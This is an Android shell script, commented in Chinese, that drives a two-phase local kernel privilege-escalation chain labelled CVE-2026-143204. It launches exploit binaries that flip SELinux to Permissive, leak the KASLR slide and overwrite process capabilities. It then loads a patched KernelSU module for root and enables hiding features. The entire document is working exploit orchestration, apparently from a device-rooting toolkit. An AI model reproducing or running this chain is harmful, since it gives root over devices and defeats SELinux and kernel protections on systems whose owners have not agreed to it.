#!/system/bin/sh
# ============================================================
# CVE-2026-143204 提权链（纯 143204 两阶段，uid2000 起点）
#   Phase 1: 143204 fake skb -> __sock_wfree 把 selinux_state.enforcing
#            0x101->0x100（Permissive），同时泄漏 KASLR slide。
#   Phase 2: 143204 fake skb -> sock_rmem_free 把 cred->cap_effective 低 32 位
#            0->0xffffffff，进程内 finit_module("allow_shell=1") 加载
#            已按 slide 打补丁的驱动（来自所选管理器同版本的 ksud/ko）。
#
# 未命中防崩溃（参考 RebirthRoot）：
#   * 未命中后绝不 kill / 强杀提权进程：二进制自己会 QUARANTINE 并 pause()，
#     继续持有已变形的 race 描述符（关闭这些 fd 可能触发内核 UAF 崩溃）。
#   * 未命中即视为「本次开机已失败」：输出 REBOOT_REQUIRED，同一开机内不再
#     自动重试（应用侧也只允许每次开机尝试一次），需要手动重启后再试。
#   * 启动前检查残留的 cve143204-p1/p2 进程：存在就拒绝执行（需重启）。
# 由 chain.sh 以 shell(uid2000) 身份调用：cve143204-run.sh <manager_pkg>
# ============================================================
set -u
D=/data/local/tmp
KSU=$D/winpad-ksu
CH=$D/winpad-hb/cve143204
KERNEL=$(uname -r)
MGR_PKG=${1:-}
P1OK=$D/cve143204_p1_ok
SLIDEF=$D/cve143204_slide.txt
P2OK=$D/cve143204_p2_ok
SULOG=$D/cve143204_su.log
LOG=$D/cve143204.log

say() { echo "[143204] $*"; }
fail() { say "$*"; echo "FLOW_RESULT=FAIL"; exit 1; }

# chain.sh 尾部会 grep /data/local/tmp/cve143204*.log 里的 REBOOT_REQUIRED=1
need_reboot() {
  say "$*"
  say "已保留隔离现场（不结束提权进程，避免关闭遗留描述符触发内核崩溃）"
  say "本应用不会自动重启：请手动重启设备后再试"
  echo "REBOOT_REQUIRED=1" > "$LOG"
  echo "FLOW_RESULT=REBOOT_REQUIRED"
  exit 3
}

# 上一轮未命中后 quarantine 在 pause() 里的 cve143204-p1/p2 仍在：绝不能碰它，
# 直接拒绝本次执行（它持有的描述符是防止内核崩溃的关键）。
LEFTOVER=""
for p in /proc/[0-9]*; do
  c=$(cat "$p/comm" 2>/dev/null)
  case "$c" in
    cve143204-p1|cve143204-p2) LEFTOVER="$LEFTOVER $c(${p#/proc/})" ;;
  esac
done
if [ -n "$LEFTOVER" ]; then
  need_reboot "检测到残留的 143204 提权进程：$LEFTOVER"
fi

[ -x "$CH/cve143204-p1" ] || fail "套件不完整：缺少 cve143204-p1"
[ -x "$CH/cve143204-p2" ] || fail "套件不完整：缺少 cve143204-p2"
[ -r "$KSU/ksu-template.ko" ] || fail "套件不完整：缺少 ksu-template.ko"
[ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
[ -x "$KSU/ksud" ] || fail "套件不完整：缺少 ksud"
[ -r "$KSU/syms.txt" ] || fail "套件不完整：缺少 syms.txt"

rm -f "$P1OK" "$SLIDEF" "$P2OK" "$SULOG" "$KSU/ksu-patched.ko" "$LOG"
rm -f "$D"/cve143204-p1*.err "$D"/cve143204-p2*.err

say "管理器后端：${MGR_PKG:-unknown}"
say "内核 $KERNEL"
say "安全策略：143204 单次尝试；未命中会保留隔离进程（不 kill），必须手动重启后再试"
say "Phase 1/3：143204 -> SELinux Permissive（引擎自取 KASLR slide）"
setsid "$CH/cve143204-p1" >/dev/null 2>"$D/cve143204-p1.err" </dev/null &
P1PID=$!
P1_OK=0
j=0
while [ "$j" -lt 300 ]; do
  if [ -s "$P1OK" ]; then P1_OK=1; break; fi
  if grep -q 'QUARANTINE' "$D/cve143204-p1.err" 2>/dev/null; then break; fi
  if ! kill -0 "$P1PID" 2>/dev/null; then break; fi
  sleep 1
  j=$((j + 1))
done
if [ "$P1_OK" != 1 ]; then
  say "Phase 1 未命中（日志 $D/cve143204-p1.err）：$(tail -c 300 "$D/cve143204-p1.err" 2>/dev/null | tr '\n' ' ')"
  need_reboot "Phase 1 失败：143204 未能把 SELinux 切到 Permissive"
fi
say "Phase 1 命中：$(cat "$P1OK")"
say "SELinux enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)（0=Permissive）"

SLIDE=$(sed -n 's/^slide=//p' "$SLIDEF" 2>/dev/null | tail -1)
if [ -z "$SLIDE" ]; then
  SLIDE=$(sed -n 's/^p1_ok slide=//p' "$P1OK" 2>/dev/null | tail -1)
fi
[ -n "$SLIDE" ] || fail "无法解析 KASLR slide"
say "KASLR slide=$SLIDE"

say "Phase 2/3：按 slide 打补丁 ksu 驱动（来自所选管理器版本）"
OUT=$("$KSU/ko_patch" "$KSU/ksu-template.ko" "$KSU/ksu-patched.ko" "$KSU/syms.txt" "$SLIDE" "$KERNEL" 2>&1)
BLINE=$(printf '%s\n' "$OUT" | grep -E 'PATCHED=' | tail -1)
say "ko_patch：${BLINE:-$OUT}"
case "$OUT" in
  *MISSING=0*) : ;;
  *) fail "ko_patch 失败：${BLINE:-$OUT}" ;;
esac
[ -s "$KSU/ksu-patched.ko" ] || fail "ko_patch 未生成 ksu-patched.ko"
say "ko vermagic：$(grep -a -o 'vermagic=[^ ]*' "$KSU/ksu-patched.ko" 2>/dev/null | head -1)"

say "Phase 3/3：143204 Phase 2 -> cap_effective -> finit_module 加载驱动"
setsid "$CH/cve143204-p2" "$SLIDE" >/dev/null 2>"$D/cve143204-p2.err" </dev/null &
P2PID=$!
P2_OK=0
j=0
while [ "$j" -lt 300 ]; do
  if [ -s "$P2OK" ]; then P2_OK=1; break; fi
  if grep -q 'QUARANTINE' "$D/cve143204-p2.err" 2>/dev/null; then break; fi
  if ! kill -0 "$P2PID" 2>/dev/null; then break; fi
  sleep 1
  j=$((j + 1))
done
if [ "$P2_OK" != 1 ]; then
  say "Phase 2 未命中（日志 $D/cve143204-p2.err）：$(tail -c 300 "$D/cve143204-p2.err" 2>/dev/null | tr '\n' ' ')"
  need_reboot "Phase 2 失败：未拿到 cap_effective 或驱动加载失败"
fi
say "Phase 2 命中：$(cat "$P2OK")"

grep -q '^kernelsu ' /proc/modules || fail "驱动未加载（/proc/modules 无 kernelsu）"
say "KernelSU 已加载：$(grep '^kernelsu ' /proc/modules)"

# 用户态收尾（参考 99233 链）：ksud install、特性开关、恢复 Enforcing
say "收尾：ksud install / 特性开关"
/system/bin/su -c "$KSU/ksud install" >/dev/null 2>&1 || say "ksud install 返回非 0（继续）"
for kv in "su_compat=1" "kernel_umount=1" "selinux_hide=1" "adb_root=0"; do
  k=${kv%%=*}
  v=${kv#*=}
  /system/bin/su -c "/data/adb/ksud feature set $k $v" >/dev/null 2>&1
done
ENF=$(getenforce 2>/dev/null)
if [ "$ENF" != "Enforcing" ]; then
  /system/bin/su -c "setenforce 1" >/dev/null 2>&1
fi
say "SELinux=$(getenforce 2>/dev/null)"
if /system/bin/su -c 'id' 2>/dev/null | grep -q 'uid=0'; then
  say "su 验证通过：$(/system/bin/su -c 'id' 2>/dev/null)"
else
  say "提示：模块已加载，但当前 shell 调用 su 未通过，请在管理器中确认"
fi
say "临时 Root：重启后失效；禁止执行 ksud unload"
echo "FLOW_RESULT=OK"
exit 0
